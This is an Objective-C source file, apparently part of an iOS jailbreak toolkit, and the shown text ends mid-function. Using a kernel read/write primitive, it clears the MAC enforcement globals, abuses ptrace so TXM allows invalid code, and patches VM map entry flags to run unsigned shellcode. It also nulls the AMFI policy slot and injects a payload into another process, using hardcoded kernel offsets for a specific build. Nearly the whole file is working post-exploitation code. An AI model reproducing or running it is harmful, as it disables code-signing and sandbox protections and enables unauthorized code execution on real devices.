#import "TCExecProbe.h"
#import "TCKernel.h"
#import "TCProcess.h"
#import "TCWatcher.h"
#import "duo_milestone.h"

#import <dlfcn.h>
#import <errno.h>
#import <mach/mach.h>
#import <poll.h>
#import <signal.h>
#import <string.h>
#import <sys/wait.h>
#import <sys/mman.h>
#import <unistd.h>

/* mach_vm_protect is a Mach trap stub exported by libsystem_kernel; the
 * SDK's mach/mach_vm.h is marked unsupported on iOS, so declare the ABI. */
extern int mach_vm_protect(uint32_t target_task, uint64_t address,
                           uint64_t size, int set_maximum,
                           int new_protection);
extern int ptrace(int request, int pid, void *addr, int data);

/*
 * xnu-13432 / 24A446 vm_map_entry layout (from the kernel type encodings and
 * the signed lara-f2 profile):
 *   +0x08 links.next (packed/PAC-signed 42-bit heap pointer)
 *   +0x10 vme_start
 *   +0x18 vme_end
 *   +0x38 vm_map_entry flags (u32), verified against 24A446 disassembly
 *   (vm_map_protect @ 0xfffffe000abceba0 and vm_map_entry_cs_associate):
 *          bits  4..6  protection
 *          bits  8..11 max_protection
 *          bit  19     0x00080000 csm_associated
 *          bit  21     0x00200000 vme_resilient_codesign (fault cs_bypass)
 *          bit  23     0x00800000 vme_xnu_user_debug
 *   vm_map header: +0x00 links.next (first entry), +0x28 nentries
 *
 * An anonymous page faulted through an entry with vme_xnu_user_debug set is
 * retyped XNU_USER_DEBUG by the pmap; SPTM allows RX permissions for that
 * frame type. Setting csm_associated makes vm_map_protect skip the TXM
 * debug-region association call. The page can then be made RX and executed.
 */
enum {
    EPEntryPrevOffset = 0x00,
    EPEntryNextOffset = 0x08,
    EPEntryStartOffset = 0x10,
    EPEntryEndOffset = 0x18,
    EPEntryFlagsOffset = 0x38,
    EPEntryScanBytes = 0x40,
    EPFlagProtShift = 4,
    EPFlagProtMask = 0x70,
    EPFlagMaxProtShift = 8,
    EPFlagMaxProtMask = 0xf00,
    EPFlagCSMAssociated = 0x00080000,
    EPFlagResilientCodesign = 0x00200000,
    EPFlagXNUUserDebug = 0x00800000,
    EPTaskMapOffset = 0x28,
    EPProcROOffset = 0x18,
    EPProcROTaskOffset = 0x08,
};

/* mov w0, #0x1337; ret */
static const uint8_t kEPPayload[] = {
    0xE0, 0x66, 0x82, 0x52, 0xC0, 0x03, 0x5F, 0xD6,
};

static NSError *EPError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:@"TweakCore.ExecProbe" code:code
                           userInfo:@{NSLocalizedDescriptionKey:
                               message ?: @"exec probe failed"}];
}

static uint64_t EPNormalizePointer(uint64_t raw) {
    if (!raw) return 0;
    /* 42-bit sign-extended form (covers the 0xfffffe... kernel map). */
    uint64_t c42 = raw & 0x3ffffffffffULL;
    if (c42 & 0x20000000000ULL) c42 |= ~0x3ffffffffffULL;
    if (c42 >= 0xffff800000000000ULL && c42 != ~0ULL) return c42;
    /* 47-bit kernel VA form: address bits 46:0, bit 55 selects TTBR1 and
     * bits 63:56 / 54:47 hold the PAC. Covers TXM objects (0xfffffd...). */
    uint64_t c47 = raw & 0x7fffffffffffULL;
    if (c47 & 0x400000000000ULL) c47 |= ~0x7fffffffffffULL;
    if (c47 >= 0xffff800000000000ULL && c47 != ~0ULL) return c47;
    uint64_t v = raw & 0x00ffffffffffffffULL;
    if (v & 0x0000800000000000ULL) v |= 0xff00000000000000ULL;
    if (v >= 0xfffff00000000000ULL && v != ~0ULL) return v;
    return c42;
}

static BOOL EPIsKernelPointer(uint64_t value) {
    return value >= 0xffff800000000000ULL && value != ~0ULL;
}

static BOOL EPRead(TCKernel *kernel, uint64_t address, void *buffer,
                   size_t size) {
    if ([kernel readAddress:address buffer:buffer size:size]) return YES;
    usleep(5000);
    return [kernel readAddress:address buffer:buffer size:size];
}

static uint64_t EPTaskForProc(TCKernel *kernel, uint64_t proc,
                              BOOL *fromProcROOut) {
    uint64_t procRO = 0, task = 0;
    if (EPRead(kernel, proc + EPProcROOffset, &procRO, sizeof(procRO))) {
        procRO = EPNormalizePointer(procRO);
        if (EPIsKernelPointer(procRO) &&
            EPRead(kernel, procRO + EPProcROTaskOffset, &task,
                   sizeof(task))) {
            task = EPNormalizePointer(task);
            if (EPIsKernelPointer(task)) {
                if (fromProcROOut) *fromProcROOut = YES;
                return task;
            }
        }
    }
    /* Fallback to proc->task offset used by the 24A446 iPad14,6 table. */
    if (EPRead(kernel, proc + 0x768, &task, sizeof(task))) {
        task = EPNormalizePointer(task);
        if (EPIsKernelPointer(task)) {
            if (fromProcROOut) *fromProcROOut = NO;
            return task;
        }
    }
    return 0;
}

static uint64_t EPMapForTask(TCKernel *kernel, uint64_t task) {
    uint64_t mapRaw = 0;
    if (!EPRead(kernel, task + EPTaskMapOffset, &mapRaw, sizeof(mapRaw)))
        return 0;
    uint64_t map = EPNormalizePointer(mapRaw);
    return EPIsKernelPointer(map) ? map : 0;
}

static BOOL EPEntryFlags(TCKernel *kernel, uint64_t entry, uint32_t *flagsOut) {
    uint64_t flagsWord = 0;
    if (!EPRead(kernel, entry + EPEntryFlagsOffset, &flagsWord,
                sizeof(flagsWord)))
        return NO;
    if (flagsOut) *flagsOut = (uint32_t)(flagsWord & 0xffffffffULL);
    return YES;
}

static BOOL EPFindEntry(TCKernel *kernel, uint64_t map, uint64_t va,
                        uint64_t *entryOut, uint32_t *flagsOut,
                        uint32_t *scannedOut) {
    uint64_t starts[2] = {0, 0};
    (void)EPRead(kernel, map + 0x00, &starts[0], sizeof(starts[0]));
    (void)EPRead(kernel, map + 0x08, &starts[1], sizeof(starts[1]));
    uint32_t scanned = 0;
    /* Fresh mmaps usually sit near the top of the chain: walk back from the
     * tail first (entry +0x00 is the prev link) to keep socket-carrier reads
     * short. Only read the link/range words (0x20 bytes) while scanning. */
    uint64_t last = EPNormalizePointer(starts[1]);
    if (EPIsKernelPointer(last) && last != map && (last & 0xf) == 0) {
        uint64_t entry = last;
        for (uint32_t i = 0; i < 512 && EPIsKernelPointer(entry); ++i) {
            uint8_t raw[0x20];
            if (!EPRead(kernel, entry, raw, sizeof(raw))) break;
            uint64_t prevRaw = 0, start = 0, end = 0;
            memcpy(&prevRaw, raw + EPEntryPrevOffset, sizeof(prevRaw));
            memcpy(&start, raw + EPEntryStartOffset, sizeof(start));
            memcpy(&end, raw + EPEntryEndOffset, sizeof(end));
            scanned++;
            if (start < end && va >= start && va < end) {
                if (flagsOut) (void)EPEntryFlags(kernel, entry, flagsOut);
                if (entryOut) *entryOut = entry;
                if (scannedOut) *scannedOut = scanned;
                return YES;
            }
            if (start >= end || end > 0x100000000000ULL) break;
            uint64_t prev = EPNormalizePointer(prevRaw);
            if (!EPIsKernelPointer(prev) || prev == entry || prev == map ||
                (prev & 0xf) != 0)
                break;
            entry = prev;
        }
    }
    /* Forward pass from the head. */
    uint64_t entry = EPNormalizePointer(starts[0]);
    for (uint32_t i = 0; i < 20000 && EPIsKernelPointer(entry); ++i) {
        uint8_t raw[0x20];
        if (!EPRead(kernel, entry, raw, sizeof(raw))) break;
        uint64_t nextRaw = 0, start = 0, end = 0;
        memcpy(&nextRaw, raw + EPEntryNextOffset, sizeof(nextRaw));
        memcpy(&start, raw + EPEntryStartOffset, sizeof(start));
        memcpy(&end, raw + EPEntryEndOffset, sizeof(end));
        scanned++;
        if (start < end && va >= start && va < end) {
            if (flagsOut) (void)EPEntryFlags(kernel, entry, flagsOut);
            if (entryOut) *entryOut = entry;
            if (scannedOut) *scannedOut = scanned;
            return YES;
        }
        uint64_t next = EPNormalizePointer(nextRaw);
        if (!EPIsKernelPointer(next) || next == entry || next == map ||
            (next & 0xf) != 0)
            break;
        entry = next;
    }
    if (scannedOut) *scannedOut = scanned;
    return NO;
}

static BOOL EPPatchEntryFlags(TCKernel *kernel, uint64_t entry,
                              uint32_t *oldFlagsOut, uint32_t *newFlagsOut) {
    uint64_t oldWord = 0;
    if (!EPRead(kernel, entry + EPEntryFlagsOffset, &oldWord,
                sizeof(oldWord)))
        return NO;
    uint32_t oldFlags = (uint32_t)(oldWord & 0xffffffffULL);
    uint32_t newFlags = oldFlags;
    newFlags = (newFlags & ~(uint32_t)EPFlagMaxProtMask) |
        (7u << EPFlagMaxProtShift);          /* max_prot = R|W|X */
    newFlags |= EPFlagCSMAssociated;          /* skip TXM in vm_map_protect */
    newFlags |= EPFlagResilientCodesign;      /* fault_info.cs_bypass = true */
    newFlags |= EPFlagXNUUserDebug;           /* XNU_USER_DEBUG frame type */
    uint64_t newWord = (oldWord & 0xffffffff00000000ULL) |
        (uint64_t)newFlags;
    if (oldFlagsOut) *oldFlagsOut = oldFlags;
    if (newFlagsOut) *newFlagsOut = newFlags;
    if (newWord == oldWord) return YES;
    BOOL ok = NO;
    if (newWord > oldWord) {
        ok = [kernel kmax64:entry + EPEntryFlagsOffset value:newWord];
    } else {
        ok = [kernel write64:entry + EPEntryFlagsOffset value:newWord
                    observed:NO];
    }
    if (!ok) return NO;
    uint64_t verify = 0;
    if (!EPRead(kernel, entry + EPEntryFlagsOffset, &verify, sizeof(verify)))
        return NO;
    return verify == newWord;
}

static NSString *EPDescribeFlags(uint32_t flags) {
    return [NSString stringWithFormat:
        @"flags=0x%08x prot=%u maxprot=%u csm=%u rcs=%u debug=%u",
        flags,
        (unsigned)((flags & EPFlagProtMask) >> EPFlagProtShift),
        (unsigned)((flags & EPFlagMaxProtMask) >> EPFlagMaxProtShift),
        (unsigned)((flags & EPFlagCSMAssociated) != 0),
        (unsigned)((flags & EPFlagResilientCodesign) != 0),
        (unsigned)((flags & EPFlagXNUUserDebug) != 0)];
}

BOOL TCExecProbeSelfTest(NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(1, @"KRW is not ready");
        return NO;
    }
    {
        int ptRet = ptrace(0 /* PT_TRACE_ME */, 0, NULL, 0);
        int ptErrno = errno;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG self ptrace(PT_TRACE_ME) ret=%d errno=%d",
            ptRet, ptErrno]);
    }
    TCProcessInfo *selfInfo =
        [TCProcess.shared processForPID:getpid()];
    // Reads above are the first ANE traffic after the KBULK prelude; the
    // transport is busy again, so the deferred log batch can go to disk now.
    TCTweakCoreWatcherLogDeferEndAndFlush();
    if (!selfInfo || !selfInfo.procAddress) {
        if (error) *error = EPError(2, @"could not resolve own proc");
        return NO;
    }
    void *page = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANON, -1, 0);
    if (page == MAP_FAILED) {
        if (error) *error = EPError(3, [NSString stringWithFormat:
            @"mmap failed errno=%d", errno]);
        return NO;
    }
    uint64_t va = (uint64_t)(uintptr_t)page;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF mmap=0x%llx proc=0x%llx",
        (unsigned long long)va,
        (unsigned long long)selfInfo.procAddress]);

    BOOL fromProcRO = NO;
    uint64_t task = EPTaskForProc(kernel, selfInfo.procAddress, &fromProcRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    if (!task || !map) {
        if (error) *error = EPError(4, [NSString stringWithFormat:
            @"task/map unavailable task=0x%llx map=0x%llx",
            (unsigned long long)task, (unsigned long long)map]);
        return NO;
    }

    /* Same TXM manifest path as the SpringBoard probe, but on our own task
     * and before the Duo setup, so it completes within seconds of KRW init. */
    uint64_t pmapRaw = 0, pmap = 0, txmRaw = 0, txm = 0;
    if (EPRead(kernel, map + 0x58, &pmapRaw, sizeof(pmapRaw))) {
        pmap = EPNormalizePointer(pmapRaw);
    }
    if (pmap && EPRead(kernel, pmap + 0x88, &txmRaw, sizeof(txmRaw))) {
        txm = EPNormalizePointer(txmRaw);
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF task=0x%llx(via=%@) map=0x%llx pmap=0x%llx "
        @"txmRaw=0x%llx txm=0x%llx",
        (unsigned long long)task, fromProcRO ? @"proc_ro" : @"proc_task",
        (unsigned long long)map, (unsigned long long)pmap,
        (unsigned long long)txmRaw, (unsigned long long)txm]);
    if (txm < 0xffff800000000000ULL || txm == ~0ULL) {
        if (error) *error = EPError(9, @"could not resolve self TXM space");
        return NO;
    }

    uint64_t allowsWord = 0;
    if (!EPRead(kernel, txm + 0x30, &allowsWord, sizeof(allowsWord))) {
        if (error) *error = EPError(10, @"self TXM allowsInvalidCode unreadable");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF txm allows=0x%llx bit0=%llu",
        (unsigned long long)allowsWord,
        (unsigned long long)(allowsWord & 1)]);
    if ((allowsWord & 1) == 0) {
        /* The TXM address-space object is read-only to XNU (a direct store
         * faults in the physical aperture). The MAC enforce globals live in
         * writable kernel __DATA: zeroing mac_proc_enforce lets
         * ptrace(PT_TRACE_ME) skip the debugger entitlement check, and
         * zeroing mac_vm_enforce lets cs_allow_invalid() pass its
         * proc_check_run_cs_invalid hook. cs_allow_invalid() then calls
         * vm_map_cs_wx_enable() -> txm_allow_invalid_code() -> selector 0x29,
         * so TXM itself flips allowsInvalidCode. */
        const uint64_t procEnforceStatic = 0xfffffe000b6481b4ULL;
        const uint64_t vmEnforceStatic = 0xfffffe000b6481ccULL;
        uint64_t procEnforce = procEnforceStatic + kernel.kernelSlide;
        uint64_t vmEnforce = vmEnforceStatic + kernel.kernelSlide;
        uint32_t beforeProc = [kernel read32OrZero:procEnforce];
        uint32_t beforeVm = [kernel read32OrZero:vmEnforce];
        uint32_t zero = 0;
        BOOL wp = [kernel writeBuffer:procEnforce input:&zero size:4];
        BOOL wv = [kernel writeBuffer:vmEnforce input:&zero size:4];
        uint32_t afterProc = [kernel read32OrZero:procEnforce];
        uint32_t afterVm = [kernel read32OrZero:vmEnforce];
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE SELF macenforce proc=0x%llx(%u->%u) vm=0x%llx(%u->%u) write=%d/%d",
            (unsigned long long)procEnforce, beforeProc, afterProc,
            (unsigned long long)vmEnforce, beforeVm, afterVm, wp, wv]);
        if (!wp || !wv || afterProc != 0 || afterVm != 0) {
            if (error) *error = EPError(11, [NSString stringWithFormat:
                @"could not clear MAC enforce globals (wp=%d wv=%d proc=%u vm=%u)",
                wp, wv, afterProc, afterVm]);
            return NO;
        }
        errno = 0;
        int ptRet = ptrace(0 /* PT_TRACE_ME */, 0, NULL, 0);
        int ptErrno = errno;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE SELF ptrace after macenforce ret=%d errno=%d",
            ptRet, ptErrno]);
        usleep(20000);
        uint64_t afterWord = 0;
        BOOL afterOK = EPRead(kernel, txm + 0x30, &afterWord,
                              sizeof(afterWord));
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE SELF txm afterOK=%d after=0x%llx bit0=%llu",
            afterOK, (unsigned long long)afterWord,
            (unsigned long long)(afterWord & 1)]);
        if (!afterOK || (afterWord & 1) == 0) {
            if (error) *error = EPError(11, [NSString stringWithFormat:
                @"PT_TRACE_ME did not set TXM allowsInvalidCode (ret=%d errno=%d after=0x%llx)",
                ptRet, ptErrno, (unsigned long long)afterWord]);
            return NO;
        }
        allowsWord = afterWord;
    }

    memcpy(page, kEPPayload, sizeof(kEPPayload));
    kern_return_t kr = mach_vm_protect(mach_task_self(),
        (mach_vm_address_t)va, 0x4000, FALSE,
        VM_PROT_READ | VM_PROT_EXECUTE);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF protect mach_vm_protect=0x%x",
        (unsigned)kr]);
    if (kr != KERN_SUCCESS) {
        if (error) *error = EPError(12, [NSString stringWithFormat:
            @"self mach_vm_protect failed kr=0x%x", (unsigned)kr]);
        return NO;
    }

    uint64_t entry = 0;
    uint32_t flags = 0, scanned = 0;
    BOOL found = EPFindEntry(kernel, map, va, &entry, &flags, &scanned);
    if (found) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE SELF found entry=0x%llx scanned=%u %@",
            (unsigned long long)entry, scanned, EPDescribeFlags(flags)]);
    } else {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE SELF entry lookup failed va=0x%llx scanned=%u",
            (unsigned long long)va, scanned]);
    }
    BOOL associated = found &&
        (flags & EPFlagCSMAssociated) &&
        (flags & EPFlagXNUUserDebug) &&
        ((flags & EPFlagProtMask) >> EPFlagProtShift) ==
            (VM_PROT_READ | VM_PROT_EXECUTE);
    if (!associated) {
        if (error) *error = EPError(13, [NSString stringWithFormat:
            @"TXM refused self debug region (found=%d flags=0x%08x)",
            found, flags]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF TXM debug region associated entry=0x%llx",
        (unsigned long long)entry]);

    __builtin___clear_cache((char *)page, (char *)page + 0x4000);
    uint32_t (*fn)(void) = (uint32_t (*)(void))((uintptr_t)page);
    uint32_t result = fn();
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF call result=0x%x", result]);
    if (result != 0x1337) {
        if (error) *error = EPError(8, [NSString stringWithFormat:
            @"unexpected payload result 0x%x", result]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"va=0x%llx entry=0x%llx scanned=%u result=0x%x",
        (unsigned long long)va, (unsigned long long)entry, scanned,
        result];
    return YES;
}

/* mac_policy_list in the 24A446 kernelcache (__DATA_CONST, read-only late):
 *   +0x00 numloaded, +0x04 max, +0x08 maxindex, +0x0c staticmax,
 *   +0x10 chunks, +0x14 freehint, +0x18 entries (mac_policy_conf **).
 * If more than the 8 static policies are loaded, entries points to a kalloc'd
 * array. Clearing the AMFI slot makes MAC_POLICY_ITERATE skip AMFI entirely
 * (mpc == NULL -> continue), so its proc_check_debug / proc_check_run_cs_invalid
 * / mmap (library validation) hooks disappear. */
static void EPNullAmfiPolicy(TCKernel *kernel) {
    const uint64_t listStatic = 0xfffffe0007e9b0c0ULL;
    const uint64_t dataConstStart = 0xfffffe0007d80000ULL;
    const uint64_t dataConstEnd = 0xfffffe0007ec0000ULL;
    uint64_t slide = kernel.kernelSlide;
    uint64_t list = listStatic + slide;
    uint32_t hdr[6] = {0};
    uint64_t entriesRaw = 0;
    if (!EPRead(kernel, list, hdr, sizeof(hdr)) ||
        !EPRead(kernel, list + 0x18, &entriesRaw, sizeof(entriesRaw))) {
        TCTweakCoreWatcherLog(@"EPMAC read mac_policy_list failed");
        return;
    }
    uint64_t entries = EPNormalizePointer(entriesRaw);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC list=0x%llx numloaded=%u max=%u maxindex=%u staticmax=%u chunks=%u freehint=%u entries=0x%llx",
        (unsigned long long)list, hdr[0], hdr[1], hdr[2], hdr[3], hdr[4], hdr[5],
        (unsigned long long)entries]);
    if (!EPIsKernelPointer(entries) || hdr[0] > 64 || hdr[2] > 64) {
        TCTweakCoreWatcherLog(@"EPMAC implausible mac_policy_list; not touching");
        return;
    }
    BOOL entriesRO = (entries >= dataConstStart + slide &&
                      entries < dataConstEnd + slide);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC entries=0x%llx %@", (unsigned long long)entries,
        entriesRO ? @"in-__DATA_CONST(RO)" : @"heap(writable?)"]);
    int amfiIndex = -1;
    for (uint32_t i = 0; i <= hdr[2] && i < 64; ++i) {
        uint64_t mpcRaw = 0;
        if (!EPRead(kernel, entries + (uint64_t)i * 8, &mpcRaw, sizeof(mpcRaw)) ||
            !mpcRaw) {
            continue;
        }
        uint64_t mpc = EPNormalizePointer(mpcRaw);
        if (!EPIsKernelPointer(mpc)) continue;
        uint64_t namePtrRaw = 0;
        char name[48] = {0};
        if (EPRead(kernel, mpc, &namePtrRaw, sizeof(namePtrRaw))) {
            uint64_t namePtr = EPNormalizePointer(namePtrRaw);
            if (EPIsKernelPointer(namePtr)) {
                (void)EPRead(kernel, namePtr, name, sizeof(name) - 1);
            }
        }
        name[sizeof(name) - 1] = '\0';
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMAC [%u] mpc=0x%llx name=%s", i,
            (unsigned long long)mpc, name[0] ? name : "?"]);
        if (strstr(name, "AppleMobileFileIntegrity") ||
            strstr(name, "AMFI")) {
            amfiIndex = (int)i;
        }
    }
    if (amfiIndex < 0) {
        TCTweakCoreWatcherLog(@"EPMAC AMFI policy not found");
        return;
    }
    if (entriesRO) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMAC AMFI at [%d] but entries array is read-only; skip", amfiIndex]);
        return;
    }
    uint64_t slot = entries + (uint64_t)amfiIndex * 8;
    BOOL zeroed = [kernel zero64:slot];
    uint64_t verify = 1;
    BOOL readOK = EPRead(kernel, slot, &verify, sizeof(verify));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC AMFI slot=0x%llx zero64=%d verify_ok=%d verify=0x%llx",
        (unsigned long long)slot, zeroed, readOK,
        (unsigned long long)verify]);
}

BOOL TCExecProbeRemote(uint64_t targetProcAddress, NSString **summary,
                       NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(20, @"KRW is not ready");
        return NO;
    }
    BOOL fromProcRO = NO;
    uint64_t task = EPTaskForProc(kernel, targetProcAddress, &fromProcRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    if (!task || !map) {
        if (error) *error = EPError(21, [NSString stringWithFormat:
            @"target task/map unavailable task=0x%llx map=0x%llx",
            (unsigned long long)task, (unsigned long long)map]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE proc=0x%llx task=0x%llx(via=%@) map=0x%llx",
        (unsigned long long)targetProcAddress, (unsigned long long)task,
        fromProcRO ? @"proc_ro" : @"proc_task", (unsigned long long)map]);

    uint64_t mmapArgs[8] = {0, 0x4000, PROT_READ | PROT_WRITE,
        MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0, 0, 0};
    uint64_t va = 0;
    NSError *callError = nil;
    if (!krw_duo_general_call_name("mmap", mmapArgs, &va, &callError)) {
        if (error) *error = callError ?: EPError(22, @"target mmap failed");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE mmap=0x%llx", (unsigned long long)va]);
    if (!va || va == ~0ULL) {
        if (error) *error = EPError(23, [NSString stringWithFormat:
            @"target mmap returned 0x%llx", (unsigned long long)va]);
        return NO;
    }

    /* Resolve the target pmap's TXM address space (pmap->txm_addr_space at
     * +0x88). The stored pointer is PAC-signed; valid kernel VAs are 47-bit
     * sign-extended (bits 46:0), which covers the 0xfffffd... TXM region. */
    uint64_t pmapRaw = 0, pmap = 0, txmRaw = 0, txm = 0;
    if (EPRead(kernel, map + 0x58, &pmapRaw, sizeof(pmapRaw))) {
        pmap = EPNormalizePointer(pmapRaw);
    }
    if (pmap && EPRead(kernel, pmap + 0x88, &txmRaw, sizeof(txmRaw))) {
        txm = EPNormalizePointer(txmRaw);
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE pmapRaw=0x%llx pmap=0x%llx txmRaw=0x%llx txm=0x%llx",
        (unsigned long long)pmapRaw, (unsigned long long)pmap,
        (unsigned long long)txmRaw, (unsigned long long)txm]);
    if (txm < 0xffff800000000000ULL || txm == ~0ULL) {
        if (error) *error = EPError(30, @"could not resolve target TXM space");
        return NO;
    }

    uint64_t txmWords[14] = {0};
    BOOL txmWordsOK = EPRead(kernel, txm, txmWords, sizeof(txmWords));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE txm dump ok=%d", txmWordsOK]);
    for (int i = 0; i < 14; ++i) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE txm[+0x%02x]=0x%016llx", i * 8,
            (unsigned long long)txmWords[i]]);
    }
    if (!txmWordsOK) {
        if (error) *error = EPError(31, @"TXM address space is unreadable");
        return NO;
    }

    uint64_t allowsWord = 0;
    if (!EPRead(kernel, txm + 0x30, &allowsWord, sizeof(allowsWord))) {
        if (error) *error = EPError(32, @"TXM allowsInvalidCode unreadable");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE txm allows=0x%llx bit0=%llu",
        (unsigned long long)allowsWord,
        (unsigned long long)(allowsWord & 1)]);
    if ((allowsWord & 1) == 0) {
        /* Same MAC-enforce bypass as the self test: with
         * mac_proc_enforce and mac_vm_enforce cleared, PT_TRACE_ME inside
         * the target passes the debugger check and cs_allow_invalid() runs
         * on both the target and its parent, which calls
         * txm_allow_invalid_code() -> selector 0x29 so TXM flips
         * allowsInvalidCode itself. */
        const uint64_t procEnforceStatic = 0xfffffe000b6481b4ULL;
        const uint64_t vmEnforceStatic = 0xfffffe000b6481ccULL;
        uint64_t procEnforce = procEnforceStatic + kernel.kernelSlide;
        uint64_t vmEnforce = vmEnforceStatic + kernel.kernelSlide;
        uint32_t zero = 0;
        BOOL wp = [kernel writeBuffer:procEnforce input:&zero size:4];
        BOOL wv = [kernel writeBuffer:vmEnforce input:&zero size:4];
        uint32_t afterProc = [kernel read32OrZero:procEnforce];
        uint32_t afterVm = [kernel read32OrZero:vmEnforce];
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE macenforce proc=0x%llx(%u) vm=0x%llx(%u) write=%d/%d",
            (unsigned long long)procEnforce, afterProc,
            (unsigned long long)vmEnforce, afterVm, wp, wv]);
        uint64_t ptraceArgs[8] = {0 /* PT_TRACE_ME */, 0, 0, 0, 0, 0, 0, 0};
        uint64_t ptraceRet = ~0ULL;
        NSError *ptraceError = nil;
        BOOL ptraceOK = krw_duo_general_call_name("ptrace", ptraceArgs,
                                                  &ptraceRet, &ptraceError);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE ptrace(PT_TRACE_ME) ok=%d ret=0x%llx err=%@",
            ptraceOK, (unsigned long long)ptraceRet,
            ptraceError.localizedDescription ?: @"none"]);
        usleep(50000);
        uint64_t afterWord = 0;
        BOOL afterOK = EPRead(kernel, txm + 0x30, &afterWord,
                              sizeof(afterWord));
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE txm afterOK=%d after=0x%llx bit0=%llu",
            afterOK, (unsigned long long)afterWord,
            (unsigned long long)(afterWord & 1)]);
        if (!afterOK || (afterWord & 1) == 0) {
            if (error) *error = EPError(33, [NSString stringWithFormat:
                @"PT_TRACE_ME did not set target TXM allowsInvalidCode "
                @"(ptraceRet=0x%llx after=0x%llx)",
                (unsigned long long)ptraceRet,
                (unsigned long long)afterWord]);
            return NO;
        }
        allowsWord = afterWord;
    }

    /* Fault the page in as a plain anonymous RW page first. */
    callError = nil;
    if (!krw_duo_general_write(va, kEPPayload, sizeof(kEPPayload),
                               &callError)) {
        if (error) *error = callError ?: EPError(26, @"target payload write failed");
        return NO;
    }
    uint8_t readback[8] = {0};
    NSError *rbError = nil;
    BOOL rbOK = krw_duo_general_read(va, readback, sizeof(readback), &rbError);
    uint64_t rbBytes = 0;
    memcpy(&rbBytes, readback, sizeof(rbBytes));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE payload written 0x%016llx readback_ok=%d bytes=0x%016llx",
        (unsigned long long)va, rbOK, (unsigned long long)rbBytes]);

    /* Prefer the Mach trap (no MAC mprotect hook). Fall back to mprotect. */
    kern_return_t kr = KERN_FAILURE;
    BOOL haveMachResult = NO;
    uint64_t taskPort = 0;
    BOOL haveTaskPort = NO;
    uint64_t selfSymAddr = (uint64_t)(uintptr_t)
        dlsym(RTLD_DEFAULT, "mach_task_self_");
    if (selfSymAddr) {
        NSError *readError = nil;
        if (krw_duo_general_read(selfSymAddr, &taskPort, sizeof(uint32_t),
                                 &readError) && taskPort) {
            haveTaskPort = YES;
        } else {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE mach_task_self_ read failed port=%llu err=%@",
                (unsigned long long)taskPort,
                readError.localizedDescription ?: @"unknown"]);
        }
    } else {
        TCTweakCoreWatcherLog(@"TCVMPROBE REMOTE mach_task_self_ unavailable");
    }
    if (haveTaskPort) {
        uint64_t vmArgs[8] = {taskPort, va, 0x4000, 0 /*set_max*/,
            VM_PROT_READ | VM_PROT_EXECUTE, 0, 0, 0};
        uint64_t vmRet = 0;
        NSError *vmError = nil;
        if (krw_duo_general_call_name("mach_vm_protect", vmArgs, &vmRet,
                                      &vmError)) {
            kr = (kern_return_t)(int32_t)(uint32_t)vmRet;
            haveMachResult = YES;
        } else {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE mach_vm_protect call failed: %@",
                vmError.localizedDescription ?: @"unknown"]);
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE mach_vm_protect ok=%d kr=0x%x",
        haveMachResult, (unsigned)kr]);

    uint64_t entry = 0;
    uint32_t flags = 0, scanned = 0;
    BOOL entryFound = EPFindEntry(kernel, map, va, &entry, &flags, &scanned);
    if (entryFound) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE found entry=0x%llx scanned=%u %@",
            (unsigned long long)entry, scanned, EPDescribeFlags(flags)]);
    } else {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE entry lookup failed va=0x%llx scanned=%u",
            (unsigned long long)va, scanned]);
    }
    uint64_t postWord = 0;
    if (entryFound && EPRead(kernel, entry + EPEntryFlagsOffset, &postWord,
                             sizeof(postWord))) {
